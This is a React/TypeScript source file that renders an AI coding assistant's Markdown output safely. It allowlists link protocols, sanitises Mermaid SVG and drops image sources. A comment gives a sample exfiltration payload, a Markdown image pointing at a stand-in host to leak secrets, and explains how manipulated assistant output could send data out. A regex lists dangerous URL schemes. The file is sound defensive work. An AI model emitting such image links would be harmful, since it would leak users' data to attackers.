import {
  Children,
  createContext,
  isValidElement,
  memo,
  useContext,
  useEffect,
  useMemo,
  useRef,
  useState,
} from 'react';
import type { Element, ElementContent, Root, Text } from 'hast';
import { unified } from 'unified';
import remarkParse from 'remark-parse';
import type { ComponentPropsWithoutRef, ReactNode } from 'react';
import ReactMarkdown, { type Components } from 'react-markdown';
import remarkGfm from 'remark-gfm';
import { GRAPH_INLINE_FENCE_LANG, parseGraphInlineReference } from '@sprint-coder/contracts';
import { InlineGraphCard } from './InlineGraphCard';
import type { ShownImage } from '../types/sprint-coder';
import { ShownImageCard } from './ConversationImage';
import { VisualBlock } from './visual/VisualBlock';

// Assistant Markdown rendering (FR-CHAT-07, §12.3). Raw HTML stays disabled by construction:
// we deliberately do not use rehype-raw, so react-markdown/remark-rehype drop any embedded HTML
// as plain text. Link protocols are allowlisted to https/mailto; anything else renders as
// inert plain text instead of an <a>. User messages are never passed through this component.

const SAFE_HREF = /^(https:\/\/|mailto:)/i;

function SafeAnchor({ href, children }: ComponentPropsWithoutRef<'a'>) {
  const safe = typeof href === 'string' && SAFE_HREF.test(href.trim());
  if (!safe) {
    // Unknown/unsafe protocol: keep the visible text but never make it a clickable link.
    return <span className="md-link-plain">{children}</span>;
  }
  return (
    // External open is Phase 4 — for now clicking only reveals the destination via the title.
    <a href={href} title={href} rel="noopener noreferrer" onClick={(e) => e.preventDefault()}>
      {children}
    </a>
  );
}

// Markdown images are an attacker-influenceable network fetch: assistant output can embed
// `![x](https://evil.example/track?leak=SECRET)` to exfiltrate data the moment the message
// renders (React itself eagerly preloads `<img src>` via a speculative `<link rel="preload">`,
// so even "never visible" framing does not help). No src ever reaches the DOM; only the alt
// text (or, failing that, the raw URL) renders as inert text, mirroring SafeAnchor above.
function SafeImage({ alt, src }: ComponentPropsWithoutRef<'img'>) {
  const label =
    typeof alt === 'string' && alt.length > 0 ? alt : typeof src === 'string' ? src : '画像';
  return (
    <span className="md-image-plain" title={typeof src === 'string' ? src : undefined}>
      {label}
    </span>
  );
}

// Resolve only actual Markdown image nodes, after parsing and any command-card partitioning.
// The binding lives on this parsed node alone. No URL from the document becomes an image src.
const boundImages = new WeakMap<Element, ShownImage>();
function DocumentImage({
  node,
  ...props
}: ComponentPropsWithoutRef<'img'> & { node?: Element | undefined }) {
  const image = node && boundImages.get(node);
  return image ? <ShownImageCard image={image} /> : <SafeImage {...props} />;
}

function placeImages(images: readonly ShownImage[] | undefined) {
  if (!images?.length) return [];
  return [
    () => (tree: Root) => {
      const byMarker = new Map(images.map((image) => [`sprint-image:${image.id}`, image]));
      const used = new Set<string>();
      function visit(parent: Root | Element) {
        for (const child of parent.children) {
          if (child.type !== 'element') continue;
          if (child.tagName !== 'img') {
            // A preview button cannot be nested inside a link.
            if (child.tagName !== 'a') visit(child);
            continue;
          }
          const src = child.properties.src;
          const image = typeof src === 'string' && byMarker.get(src);
          if (!image) continue;
          child.properties = {};
          if (used.has(image.id)) child.tagName = 'span';
          else {
            boundImages.set(child, image);
            used.add(image.id);
          }
        }
      }
      visit(tree);
      for (const image of byMarker.values()) {
        if (used.has(image.id)) continue;
        const node: Element = { type: 'element', tagName: 'img', properties: {}, children: [] };
        boundImages.set(node, image);
        tree.children.push(node);
      }
    },
  ];
}

type MarkdownElementProps<Tag extends 'pre' | 'table'> = ComponentPropsWithoutRef<Tag> & {
  node?: unknown;
};

export function StandardPreBlock({ children, node, ...rest }: MarkdownElementProps<'pre'>) {
  void node;
  const preRef = useRef<HTMLPreElement>(null);
  const [copied, setCopied] = useState(false);

  function handleCopy() {
    const text = preRef.current?.textContent ?? '';
    if (!text) return;
    navigator.clipboard
      ?.writeText(text)
      .then(() => {
        setCopied(true);
        window.setTimeout(() => {
          if (preRef.current) setCopied(false);
        }, 1500);
      })
      .catch(() => undefined);
  }

  return (
    <div className="md-pre-wrap">
      <button type="button" className="md-copy-btn" onClick={handleCopy}>
        {copied ? 'コピーしました' : 'コピー'}
      </button>
      <pre ref={preRef} {...rest}>
        {children}
      </pre>
    </div>
  );
}

const MAX_MERMAID_SOURCE_LENGTH = 20_000;
const MAX_MERMAID_LINES = 300;
const MAX_MERMAID_DIAGRAMS = 4;
const MAX_MERMAID_TOTAL_SOURCE_LENGTH = 40_000;
const MAX_VISUAL_BLOCKS = 4;
const MAX_VISUAL_TOTAL_LENGTH = 40_000;
const MERMAID_RESOURCE_REFERENCE =
  /(?:https?:)?\/\/|(?:data|file|javascript|vbscript):|url\s*\(|<\s*(?:img|image|link|style)\b|@\{[^}]*\bimg\s*:|\b(?:image|icon|themeCSS)\s*:/i;
let nextMermaidId = 1;

function mermaidSource(children: ReactNode): string | null {
  if (!isValidElement<{ className?: string; children?: ReactNode }>(children)) return null;
  if (children.props.className !== 'language-mermaid') return null;
  return String(children.props.children ?? '').replace(/\n$/, '');
}

function graphAnchorSource(children: ReactNode): string | null {
  if (!isValidElement<{ className?: string; children?: ReactNode }>(children)) return null;
  if (children.props.className !== `language-${GRAPH_INLINE_FENCE_LANG}`) return null;
  return String(children.props.children ?? '').replace(/\n$/, '');
}

function PreBlock(props: MarkdownElementProps<'pre'> & { isStreaming: boolean }) {
  const { isStreaming, children, ...rest } = props;
  if (isValidElement<{ className?: string; children?: ReactNode }>(children)) {
    const language = children.props.className;
    if (language === 'language-sprint-visual' || language === 'language-sprint-visual-fallback') {
      if (isStreaming) return <p>図を準備しています</p>;
      return (
        <VisualBlock
          source={String(children.props.children ?? '').replace(/\n$/, '')}
          code={children}
          overBudget={language === 'language-sprint-visual-fallback'}
        />
      );
    }
  }
  const anchor = graphAnchorSource(children);
  if (anchor !== null) {
    // Main appends this block when a graph tool renders a diagram mid-reply, so unlike Mermaid it
    // renders while streaming too: the card belongs beside the text that produced it. A model can
    // type the same fence, so a body that is not a well-formed reference stays ordinary code, and
    // the card itself only appears when the reference names a graph this Task really saved.
    const reference = parseGraphInlineReference(anchor);
    if (reference !== null)
      return (
        <InlineGraphCard
          reference={reference}
          fallback={<StandardPreBlock {...rest}>{children}</StandardPreBlock>}
        />
      );
  }
  const source = mermaidSource(children);
  if (source === null || isStreaming)
    return <StandardPreBlock {...rest}>{children}</StandardPreBlock>;
  return (
    <MermaidDiagram
      source={source}
      fallback={<StandardPreBlock {...rest}>{children}</StandardPreBlock>}
    />
  );
}

function MermaidDiagram({ source, fallback }: { source: string; fallback: ReactNode }) {
  const [rendered, setRendered] = useState<{ source: string; svg: string } | null>(null);
  const invalidInput =
    source.length === 0 ||
    source.length > MAX_MERMAID_SOURCE_LENGTH ||
    source.split('\n').length > MAX_MERMAID_LINES ||
    MERMAID_RESOURCE_REFERENCE.test(source);

  useEffect(() => {
    if (invalidInput) return;
    let current = true;
    const id = `sprint-coder-mermaid-${nextMermaidId++}`;
    void import('mermaid')
      .then(async ({ default: mermaid }) => {
        mermaid.initialize({
          startOnLoad: false,
          securityLevel: 'strict',
          htmlLabels: false,
          flowchart: { htmlLabels: false },
          suppressErrorRendering: true,
        });
        const rendered = await mermaid.render(id, source);
        if (current) setRendered({ source, svg: sanitizeMermaidSvg(rendered.svg) });
      })
      .catch(() => {
        if (current) setRendered(null);
      });
    return () => {
      current = false;
    };
  }, [invalidInput, source]);

  const svg = rendered?.source === source ? rendered.svg : null;
  if (invalidInput || svg === null) return fallback;
  return (
    <div
      className="md-mermaid"
      role="img"
      aria-label="会話内の図"
      dangerouslySetInnerHTML={{ __html: svg }}
    />
  );
}

export function sanitizeMermaidSvg(svg: string): string {
  const document = new DOMParser().parseFromString(svg, 'image/svg+xml');
  const root = document.documentElement;
  if (root.localName !== 'svg' || document.querySelector('parsererror') !== null)
    throw new Error('Invalid Mermaid SVG');
  const nonElementNodes = document.createNodeIterator(
    root,
    NodeFilter.SHOW_CDATA_SECTION |
      NodeFilter.SHOW_COMMENT |
      NodeFilter.SHOW_PROCESSING_INSTRUCTION,
  );
  const nodesToRemove: Node[] = [];
  for (let node = nonElementNodes.nextNode(); node !== null; node = nonElementNodes.nextNode())
    nodesToRemove.push(node);
  for (const node of nodesToRemove) node.parentNode?.removeChild(node);
  const allowedTags = new Set([
    'svg',
    'g',
    'path',
    'rect',
    'circle',
    'ellipse',
    'line',
    'polyline',
    'polygon',
    'text',
    'tspan',
    'defs',
    'marker',
    'lineargradient',
    'radialgradient',
    'stop',
    'clippath',
    'mask',
    'pattern',
    'title',
    'desc',
    'use',
  ]);
  const allowedAttributes = new Set([
    'id',
    'class',
    'role',
    'aria-label',
    'aria-labelledby',
    'aria-describedby',
    'xmlns',
    'viewbox',
    'width',
    'height',
    'x',
    'y',
    'x1',
    'x2',
    'y1',
    'y2',
    'cx',
    'cy',
    'r',
    'rx',
    'ry',
    'd',
    'points',
    'transform',
    'opacity',
    'fill',
    'fill-opacity',
    'fill-rule',
    'stroke',
    'stroke-width',
    'stroke-opacity',
    'stroke-linecap',
    'stroke-linejoin',
    'stroke-dasharray',
    'stroke-dashoffset',
    'font-family',
    'font-size',
    'font-style',
    'font-weight',
    'text-anchor',
    'dominant-baseline',
    'dx',
    'dy',
    'offset',
    'stop-color',
    'stop-opacity',
    'gradientunits',
    'gradienttransform',
    'spreadmethod',
    'markerwidth',
    'markerheight',
    'markerunits',
    'orient',
    'refx',
    'refy',
    'preserveaspectratio',
    'clip-path',
    'mask',
    'marker-start',
    'marker-mid',
    'marker-end',
    'href',
    'xlink:href',
  ]);
  for (const element of [...document.querySelectorAll('*')]) {
    if (!allowedTags.has(element.localName.toLowerCase())) {
      element.remove();
      continue;
    }
    for (const attribute of [...element.attributes]) {
      const name = attribute.name.toLowerCase();
      const value = attribute.value.trim();
      const urlReferences = [...value.matchAll(/url\(\s*(['"]?)([^)'"\s]+)\1\s*\)/gi)].map(
        (match) => match[2] ?? '',
      );
      if (!allowedAttributes.has(name)) element.removeAttribute(attribute.name);
      else if ((name === 'href' || name === 'xlink:href') && !/^#[A-Za-z_][\w:.-]*$/.test(value))
        element.removeAttribute(attribute.name);
      else if (
        /url\s*\(/i.test(value) &&
        (urlReferences.length === 0 ||
          urlReferences.some((reference) => !/^#[A-Za-z_][\w:.-]*$/.test(reference)))
      )
        element.removeAttribute(attribute.name);
    }
  }
  return new XMLSerializer().serializeToString(root);
}

function TableBlock({ children, node, ...rest }: MarkdownElementProps<'table'>) {
  void node;
  return (
    <div className="md-table-wrap">
      <table {...rest}>{children}</table>
    </div>
  );
}

/**
 * Memoized on its props (issue #863): a Chat re-renders on every Team update, and re-parsing every
 * message of the conversation each time kept the Renderer busy while a large Team worked.
 */
export const Markdown = memo(function Markdown({
  content,
  isStreaming = false,
  images,
  layout,
}: {
  content: string;
  isStreaming?: boolean;
  images?: readonly ShownImage[] | undefined;
  layout?: DocumentLayout;
}) {
  const components = useMemo(
    () => ({
      a: SafeAnchor,
      pre: (props: MarkdownElementProps<'pre'>) => (
        <PreBlock {...props} isStreaming={isStreaming} />
      ),
      img: DocumentImage,
      table: TableBlock,
    }),
    [isStreaming],
  );
  if (layout) {
    return (
      <LayoutContext.Provider value={layout}>
        <ResolvedDocument
          content={content}
          images={images}
          offsets={layout.offsets}
          repository={layout.repository}
          workEnd={layout.workEnd}
          components={components}
        />
      </LayoutContext.Provider>
    );
  }
  return (
    <div className="md-body">
      <ReactMarkdown
        remarkPlugins={[remarkGfm, remarkDiagramBudget]}
        rehypePlugins={placeImages(images)}
        components={components}
      >
        {content}
      </ReactMarkdown>
    </div>
  );
});

type DocumentLayout = {
  workEnd?: number | undefined;
  repository?: { start: number; end: number };
  offsets: readonly number[];
  render: (
    sections: readonly ReactNode[],
    crossed: ReadonlySet<number>,
    blocks: readonly ElementContent[],
  ) => ReactNode;
};

// Command output and control state can change without changing the document.
// The context consumer still renders the latest cards in that case.
const ResolvedDocument = memo(
  function ResolvedDocument({
    content,
    images,
    offsets,
    repository,
    workEnd,
    components,
  }: {
    repository: DocumentLayout['repository'];
    images: readonly ShownImage[] | undefined;
    workEnd: number | undefined;
    content: string;
    offsets: readonly number[];
    components: Components;
  }) {
    return (
      <ReactMarkdown
        remarkPlugins={[
          remarkGfm,
          () => (tree: ReturnType<typeof documentParser.parse>) => {
            if (workEnd !== undefined) separateSummary(tree, content, workEnd);
          },
          remarkDiagramBudget,
        ]}
        rehypePlugins={[
          () => (tree: Root) => partitionDocument(tree, content, offsets, repository),
          ...placeImages(images),
        ]}
        components={{ ...components, article: DocumentRow }}
      >
        {content}
      </ReactMarkdown>
    );
  },
  (a, b) =>
    a.content === b.content &&
    a.images === b.images &&
    a.workEnd === b.workEnd &&
    a.components === b.components &&
    a.repository?.start === b.repository?.start &&
    a.repository?.end === b.repository?.end &&
    a.offsets.length === b.offsets.length &&
    a.offsets.every((offset, i) => offset === b.offsets[i]),
);

// One stable component owns the entire row, including when there is only a command.
// Only our transform creates an article. Raw HTML is never parsed as elements.
const LayoutContext = createContext<DocumentLayout | null>(null);
function DocumentRow({ children, node }: { children?: ReactNode; node?: Element | undefined }) {
  const layout = useContext(LayoutContext);
  const sections = Children.toArray(children).map((child) =>
    isValidElement<{ children?: ReactNode }>(child) && child.props.children != null ? child : null,
  );
  const crossed = node?.properties.crossed;
  return layout?.render(
    sections,
    new Set(Array.isArray(crossed) ? crossed.map(Number) : []),
    node?.children ?? [],
  );
}

// Text nodes have *decoded* values. Walk the original token positions so an
// escape, character reference, surrogate pair or CRLF cannot straddle a card.
const tokenParser = unified().use(remarkParse);

const documentParser = unified().use(remarkParse).use(remarkGfm);

// A blank line normally separates the summary. If an unfinished code or HTML
// block consumes it, keep the exact work-only block and resolve the rest together.
// Whitespace in its place preserves all source offsets, including card positions.
function separateSummary(
  tree: ReturnType<typeof documentParser.parse>,
  source: string,
  end: number,
) {
  const open = tree.children.find(
    (node) =>
      (node.type === 'code' || node.type === 'html') &&
      (node.position?.start.offset ?? Infinity) < end &&
      (node.position?.end.offset ?? 0) > end + 2,
  );
  const start = open?.position?.start.offset;
  if (start === undefined) return;
  const work = source.slice(0, end);
  const block = documentParser.parse(work).children.at(-1);
  if (!block || block.position?.start.offset !== start) return;
  const masked =
    source.slice(0, start) + work.slice(start).replace(/[^\r\n]/g, ' ') + source.slice(end);
  const { children } = documentParser.parse(masked);
  const next = children.findIndex((child) => (child.position?.start.offset ?? Infinity) >= end);
  children.splice(next < 0 ? children.length : next, 0, block);
  tree.children = children;
}

function decodedCuts(node: Text, source: string, cuts: number[]) {
  const start = node.position?.start.offset ?? 0;
  const end = node.position?.end.offset ?? start;
  const offsets: number[] = [];
  const entities = new Map<string, string>();
  let index = start;
  let value = 0;
  for (const cut of cuts) {
    while (index < cut && index < end) {
      const point = source.codePointAt(index)!;
      let token = String.fromCodePoint(point);
      let decoded = token;
      if (token === '\\' && /[!-/:-@[-`{-~]/.test(source[index + 1] ?? '')) {
        decoded = source[index + 1]!;
        token += decoded;
      } else if (token === '&') {
        const entity = /^&(?:#[xX][\da-fA-F]{1,6}|#\d{1,7}|[A-Za-z][A-Za-z0-9]{1,31});/.exec(
          source.slice(index, index + 35),
        )?.[0];
        if (entity) {
          let replacement = entities.get(entity);
          if (replacement === undefined) {
            const paragraph = tokenParser.parse(entity).children[0];
            const text = paragraph?.type === 'paragraph' ? paragraph.children[0] : undefined;
            replacement = text?.type === 'text' ? text.value : entity;
            entities.set(entity, replacement);
          }
          if (replacement !== entity) {
            token = entity;
            decoded = replacement;
          }
        }
      } else if (token === '\r' && source[index + 1] === '\n') {
        token = '\r\n';
        decoded = node.value[value] === '\r' ? token : '\n';
      }
      // List indentation and quote prefixes may have been stripped by remark.
      if (node.value.startsWith(decoded, value)) value += decoded.length;
      else if (!/^[\s>]+$/u.test(token)) return null;
      index += token.length;
    }
    offsets.push(value);
  }
  return offsets;
}

// Split the resolved tree, never the Markdown input. Only containers that
// permit independent siblings are reopened. A link, fence, table, etc. belongs
// to its starting section, not to the location of its closing delimiter.
function partitionDocument(
  tree: Root,
  source: string,
  offsets: readonly number[],
  repository: DocumentLayout['repository'],
) {
  // Restore literal underscores before slicing the document. A split text
  // node still carries its parent's original offsets, so it is too late there.
  if (repository) {
    const { start, end } = repository;
    function restore(parent: Root | Element) {
      parent.children.forEach((child, index) => {
        if (child.type !== 'element') return;
        const from = child.position?.start.offset,
          to = child.position?.end.offset;
        if (from === undefined || to === undefined || from >= end || to <= start) return;
        if (from >= start && to <= end && (child.tagName === 'em' || child.tagName === 'strong')) {
          parent.children[index] = {
            type: 'text',
            value: source.slice(from, to),
            position: child.position,
          };
        } else {
          restore(child);
          // The repository can open emphasis which closes on another line.
          // Keep nested markup and put back both literal delimiters.
          if (
            from >= start &&
            from < end &&
            to > end &&
            source[from] === '_' &&
            (child.tagName === 'em' || child.tagName === 'strong')
          ) {
            const marker = child.tagName === 'strong' ? '__' : '_';
            child.tagName = 'span';
            child.children.unshift({ type: 'text', value: marker });
            child.children.push({ type: 'text', value: marker });
          }
        }
      });
    }
    restore(tree);
  }
  const crossed = new Set<number>();
  const sections: Element[] = Array.from({ length: offsets.length + 1 }, () => ({
    type: 'element',
    tagName: 'div',
    properties: { className: ['md-body'] },
    children: [],
  }));
  function sectionAt(pos: number) {
    let low = 0,
      high = offsets.length;
    while (low < high) {
      const mid = (low + high) >>> 1;
      if (offsets[mid]! <= pos) low = mid + 1;
      else high = mid;
    }
    return low;
  }
  function distribute(
    node: ElementContent,
    fallback: number,
    emit: (index: number, child: ElementContent) => void,
  ) {
    const start = node.position?.start.offset;
    const end = node.position?.end.offset;
    const first = start === undefined ? fallback : sectionAt(start);
    if (end === undefined || first === offsets.length || offsets[first]! >= end) {
      emit(first, node);
      return;
    }
    if (node.type === 'text') {
      const cuts = offsets.slice(first, sectionAt(end - 1));
      const decoded = decodedCuts(node, source, cuts);
      // If a future extension rewrites a literal in an unfamiliar way, keep
      // just that span inert, with its own raw offsets. Never reparse a tail.
      const value = decoded ? node.value : source.slice(start, end);
      const stops = decoded ?? cuts.map((cut) => cut - (start ?? 0));
      let from = 0;
      stops.push(value.length);
      stops.forEach((to, i) => {
        if (to > from) emit(first + i, { ...node, value: value.slice(from, to) });
        from = to;
      });
      return;
    }
    if (
      node.type !== 'element' ||
      !['p', 'blockquote', 'ul', 'ol', 'li'].includes(node.tagName) ||
      !node.children.length
    ) {
      // The whole construct belongs to its opening section. Its suffix cannot
      // also be substituted with a verbatim draft in a later section.
      for (let i = first; i < offsets.length && offsets[i]! < end; i++) crossed.add(offsets[i]!);
      emit(first, node);
      return;
    }
    const groups = new Map<number, Element>();
    let ordinal = Number(node.properties.start ?? 1);
    for (const child of node.children) {
      if (!child.position && child.type === 'text' && !child.value.trim() && node.tagName !== 'li')
        continue;
      distribute(child, first, (index, part) => {
        let container = groups.get(index);
        if (!container) {
          container = { ...node, children: [] };
          if (node.tagName === 'ol') container.properties = { ...node.properties, start: ordinal };
          groups.set(index, container);
        }
        container.children.push(part);
      });
      if (child.type === 'element' && child.tagName === 'li') ordinal++;
    }
    for (const [index, group] of groups) emit(index, group);
  }
  for (const node of tree.children) {
    if (node.type === 'doctype' || (!node.position && node.type === 'text' && !node.value.trim()))
      continue;
    // The generated footnote section is a single document footer.
    distribute(node, offsets.length, (index, part) => sections[index]!.children.push(part));
  }
  tree.children = [
    {
      type: 'element',
      tagName: 'article',
      properties: { crossed: [...crossed] },
      children: sections,
    },
  ];
}

function remarkDiagramBudget() {
  return (tree: unknown): void => {
    let diagrams = 0;
    let totalSourceLength = 0;
    let visuals = 0;
    let visualLength = 0;
    const walk = (node: unknown): void => {
      if (typeof node !== 'object' || node === null) return;
      const record = node as {
        type?: unknown;
        lang?: unknown;
        value?: unknown;
        children?: unknown;
      };
      if (record.type === 'code' && record.lang === 'mermaid') {
        diagrams += 1;
        totalSourceLength += typeof record.value === 'string' ? record.value.length : 0;
        if (diagrams > MAX_MERMAID_DIAGRAMS || totalSourceLength > MAX_MERMAID_TOTAL_SOURCE_LENGTH)
          record.lang = 'mermaid-fallback';
      }
      if (record.type === 'code' && record.lang === 'sprint-visual') {
        visuals += 1;
        visualLength += typeof record.value === 'string' ? record.value.length : 0;
        if (visuals > MAX_VISUAL_BLOCKS || visualLength > MAX_VISUAL_TOTAL_LENGTH)
          record.lang = 'sprint-visual-fallback';
      }
      if (Array.isArray(record.children)) for (const child of record.children) walk(child);
    };
    walk(tree);
  };
}
